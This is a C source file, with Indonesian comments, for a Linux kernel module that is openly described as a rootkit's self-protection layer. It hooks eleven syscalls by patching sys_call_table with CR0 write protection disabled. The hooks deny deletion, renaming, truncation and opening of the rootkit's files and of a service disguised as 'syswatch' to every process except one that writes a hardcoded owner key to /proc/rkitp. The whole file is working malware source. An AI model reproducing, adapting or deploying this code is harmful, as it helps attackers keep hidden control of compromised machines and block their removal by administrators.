
/*
 * protect.c - proteksi hapus/ubah path rkit (Lapis2: "command spesial" owner)
 *
 * Dijaga (prefix): /.rtkit/**, /var/lib/rkit/state*, syswatch.service
 * Operasi tulis (unlink/unlinkat/rename/renameat/truncate/ftruncate/open tulis)
 * -> DITOLAK EPERM untuk semua pemanggil, KECUALI membawa kunci owner:
 *      RTKIT_KEY=<hex32>   (hanya pemilik rootkit yang tahu nilainya)
 *
 * Kunci: FNV-1a(plaintext) di-hardcode (bukan string plaintext di binari).
 * Hook: tulis langsung sys_call_table + CR0.WP (pola sama syscall_hook.c),
 *       argumen individual (kver.h L4X_OLD_ARGS, kernel < 4.17).
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/string.h>
#include <linux/errno.h>
#include <linux/slab.h>
#include <linux/sched.h>
#include <linux/file.h>
#include <linux/fs.h>
#include <linux/fcntl.h>
#include <linux/dcache.h>
#include <linux/uaccess.h>
#include <linux/kallsyms.h>
#include <linux/proc_fs.h>
#include <linux/preempt.h>
#include <asm/unistd.h>

#include "kver.h"
#include "l4x.h"

#if !defined(L4X_OLD_ARGS) || !L4X_OLD_ARGS
#error "protect.c: konvensi argumen individual (< kernel 4.17) saja"
#endif

#define PC_PATH_MAX 128
#define PC_N 11

static const char g_keyhex[] = "5435bcdcd1057e3405d4d677f0ddbb00";
static const char g_evtag[] = "RTKIT_KEY=";
static unsigned long g_keyh;
static unsigned long *g_tab;
static void *g_o[PC_N];

static const char *g_pfx[] = {
	"/.rtkit",
	"/var/lib/rkit/state",
	"/etc/systemd/system/syswatch.service",
	NULL
};

static int pc_prot(const char *p)
{
	int i;
	if (!p || !p[0])
		return 0;
	for (i = 0; g_pfx[i]; i++) {
		int n = (int)strlen(g_pfx[i]);
		if (!strncmp(p, g_pfx[i], n) &&
		    (p[n] == '\0' || p[n] == '/' || p[n] == '.'))
			return 1;
	}
	if (strstr(p, ".rtkit"))
		return 1;
	return 0;
}

static unsigned long pc_fnv(const unsigned char *b, int n)
{
	unsigned long h = 1469598103934665603UL;
	int i;
	for (i = 0; i < n; i++) {
		h ^= b[i];
		h *= 1099511628211UL;
	}
	return h;
}

static void pc_keyinit(void)
{
	unsigned char pt[16];
	int j, half = 0, cnt = 0;
	unsigned char hi = 0;
	for (j = 0; g_keyhex[j] && cnt < 16; j++) {
		unsigned char c = (unsigned char)g_keyhex[j], v;
		if (c >= '0' && c <= '9')
			v = c - '0';
		else if (c >= 'a' && c <= 'f')
			v = c - 'a' + 10;
		else
			break;
		if (!half) {
			hi = (unsigned char)(v << 4);
			half = 1;
		} else {
			pt[cnt++] = (unsigned char)(hi | v);
			half = 0;
		}
	}
	g_keyh = pc_fnv(pt, 16);
}

/* ===== authorization: PID + rantai parent via /proc/rkitp (bukan env) ===== */
#define PC_AUTH_MAX 8
static struct {
	pid_t pid;
	unsigned long exp;
} g_auth[PC_AUTH_MAX];
static struct proc_dir_entry *g_pauth;

static void pc_auth_add(pid_t p)
{
	int i, old = 0;

	for (i = 0; i < PC_AUTH_MAX; i++) {
		if (g_auth[i].pid == p) {
			g_auth[i].exp = jiffies + 60UL * 60 * HZ;
			return;
		}
		if (time_before(g_auth[i].exp, g_auth[old].exp))
			old = i;
	}
	for (i = 0; i < PC_AUTH_MAX; i++) {
		if (!g_auth[i].pid || time_after(jiffies, g_auth[i].exp)) {
			old = i;
			break;
		}
	}
	g_auth[old].pid = p;
	g_auth[old].exp = jiffies + 60UL * 60 * HZ;
}

static int pc_pid_authed(pid_t tgid)
{
	int i;

	for (i = 0; i < PC_AUTH_MAX; i++)
		if (g_auth[i].pid == tgid && time_before(jiffies, g_auth[i].exp))
			return 1;
	return 0;
}

static int pc_owner(void)
{
	struct task_struct *t = current;
	int hops = 0;

	if (!t)
		return 0;
	while (t && hops++ < 40) {
		if (pc_pid_authed(t->tgid))
			return 1;
		if (t->pid <= 1)
			break;
		t = t->real_parent;
	}
	return 0;
}

int l4x_owner(void)
{
	return pc_owner();
}

/* tulis "key <hex32>" ke /proc/rkitp -> auth PID pemanggil (+keturunannya) */
static ssize_t pc_auth_write(struct file *f, const char __user *ub,
			     size_t cnt, loff_t *p)
{
	char b[64];
	size_t n = cnt < 63 ? cnt : 63;

	(void)f;
	(void)p;
	if (copy_from_user(b, ub, n))
		return -EFAULT;
	b[n] = '\0';
	if (n && b[n - 1] == '\n')
		b[--n] = '\0';
	if (!strncmp(b, "key ", 4)) {
		unsigned char pt[16];
		int j, half = 0, cnt2 = 0;
		unsigned char hi = 0;

		for (j = 0; j < 32 && b[4 + j]; j++) {
			unsigned char c = (unsigned char)b[4 + j], v;

			if (c >= '0' && c <= '9')
				v = c - '0';
			else if (c >= 'a' && c <= 'f')
				v = c - 'a' + 10;
			else if (c >= 'A' && c <= 'F')
				v = c - 'A' + 10;
			else {
				cnt2 = -1;
				break;
			}
			if (!half) {
				hi = (unsigned char)(v << 4);
				half = 1;
			} else {
				pt[cnt2++] = (unsigned char)(hi | v);
				half = 0;
			}
		}
		if (cnt2 == 16 && pc_fnv(pt, 16) == g_keyh) {
			pc_auth_add(current->tgid);
			return (ssize_t)cnt;
		}
		return -EPERM;
	}
	return -EINVAL;
}

static const struct file_operations g_pauth_fops = {
	.owner = THIS_MODULE,
	.write = pc_auth_write,
};

#define PC_CHK(u) do { \
	char b_[PC_PATH_MAX]; \
	if ((u) && strncpy_from_user(b_, (u), PC_PATH_MAX) > 0) { \
		b_[PC_PATH_MAX - 1] = '\0'; \
		if (pc_prot(b_) && !pc_owner()) \
			return -EPERM; \
	} \
} while (0)

static long pc_unlink(const char __user *pn)
{
	PC_CHK(pn);
	return ((long (*)(const char __user *))g_o[0])(pn);
}

static long pc_unlinkat(int d, const char __user *pn, int fl)
{
	PC_CHK(pn);
	return ((long (*)(int, const char __user *, int))g_o[1])(d, pn, fl);
}

static long pc_rename(const char __user *a, const char __user *b)
{
	PC_CHK(a);
	PC_CHK(b);
	return ((long (*)(const char __user *, const char __user *))g_o[2])(a, b);
}

static long pc_renameat(int o, const char __user *a, int n, const char __user *b)
{
	PC_CHK(a);
	PC_CHK(b);
	return ((long (*)(int, const char __user *, int,
			  const char __user *))g_o[3])(o, a, n, b);
}

static long pc_truncate(const char __user *pn, long l)
{
	PC_CHK(pn);
	return ((long (*)(const char __user *, long))g_o[4])(pn, l);
}

static long pc_ftruncate(int fd, long l)
{
	char b[PC_PATH_MAX];
	struct file *f;
	if (fd >= 0 && (f = fget(fd)) != NULL) {
		char *r = d_path(&f->f_path, b, PC_PATH_MAX);
		fput(f);
		if (!IS_ERR(r) && pc_prot(b) && !pc_owner())
			return -EPERM;
	}
	return ((long (*)(int, long))g_o[5])(fd, l);
}

static long pc_open(const char __user *pn, int fl, umode_t m)
{
	PC_CHK(pn);
	return ((long (*)(const char __user *, int, umode_t))g_o[6])(pn, fl, m);
}

static long pc_openat(int d, const char __user *pn, int fl, umode_t m)
{
	PC_CHK(pn);
	return ((long (*)(int, const char __user *, int,
			  umode_t))g_o[7])(d, pn, fl, m);
}

static long pc_chdir(const char __user *pn)

{

PC_CHK(pn);

return ((long (*)(const char __user *))g_o[8])(pn);

}



static long pc_symlink(const char __user *a, const char __user *b)

{

PC_CHK(a);

PC_CHK(b);

return ((long (*)(const char __user *, const char __user *))g_o[9])(a, b);

}



static long pc_symlinkat(const char __user *a, int d, const char __user *b)

{

PC_CHK(a);

PC_CHK(b);

return ((long (*)(const char __user *, int, const char __user *))g_o[10])(a, d, b);

}



static void pc_set(int nr, int idx, unsigned long fn)
{
	unsigned long cr0;
	g_o[idx] = (void *)g_tab[nr];
	cr0 = read_cr0();
	write_cr0(cr0 & ~0x10000UL); /* CR0.WP off */
	g_tab[nr] = fn;
	write_cr0(cr0);
}

static void pc_unset(int nr, int idx)
{
	unsigned long cr0;
	if (!g_o[idx])
		return;
	cr0 = read_cr0();
	write_cr0(cr0 & ~0x10000UL);
	g_tab[nr] = (unsigned long)g_o[idx];
	write_cr0(cr0);
}

int l4x_protect_init(void)
{
	unsigned long addr;

	pc_keyinit();
	g_pauth = proc_create("rkitp", 0200, NULL, &g_pauth_fops);
	if (!g_pauth)
		pr_warn("l4x: protect: /proc/rkitp gagal dibuat\n");
	addr = kallsyms_lookup_name("sys_call_table");
	if (!addr) {
		pr_warn("l4x: protect: sys_call_table tak ditemukan\n");
		return -ENOENT;
	}
	g_tab = (unsigned long *)addr;

	pc_set(__NR_unlink, 0, (unsigned long)pc_unlink);
	pc_set(__NR_unlinkat, 1, (unsigned long)pc_unlinkat);
	pc_set(__NR_rename, 2, (unsigned long)pc_rename);
	pc_set(__NR_renameat, 3, (unsigned long)pc_renameat);
	pc_set(__NR_truncate, 4, (unsigned long)pc_truncate);
	pc_set(__NR_ftruncate, 5, (unsigned long)pc_ftruncate);
	pc_set(__NR_open, 6, (unsigned long)pc_open);
	pc_set(__NR_openat, 7, (unsigned long)pc_openat);
	pc_set(__NR_chdir, 8, (unsigned long)pc_chdir);
	pc_set(__NR_symlink, 9, (unsigned long)pc_symlink);
	pc_set(__NR_symlinkat, 10, (unsigned long)pc_symlinkat);

	pr_info("l4x: protect aktif - 11 syscall (4-lapis) (kunci=RTKIT_KEY)\n");
	return 0;
}

void l4x_protect_exit(void)
{
	if (g_pauth) {
		proc_remove(g_pauth);
		g_pauth = NULL;
	}
	if (!g_tab)
		return;
	pc_unset(__NR_unlink, 0);
	pc_unset(__NR_unlinkat, 1);
	pc_unset(__NR_rename, 2);
	pc_unset(__NR_renameat, 3);
	pc_unset(__NR_truncate, 4);
	pc_unset(__NR_ftruncate, 5);
	pc_unset(__NR_open, 6);
	pc_unset(__NR_openat, 7);
	pc_unset(__NR_chdir, 8);
	pc_unset(__NR_symlink, 9);
	pc_unset(__NR_symlinkat, 10);
	g_tab = NULL;
}
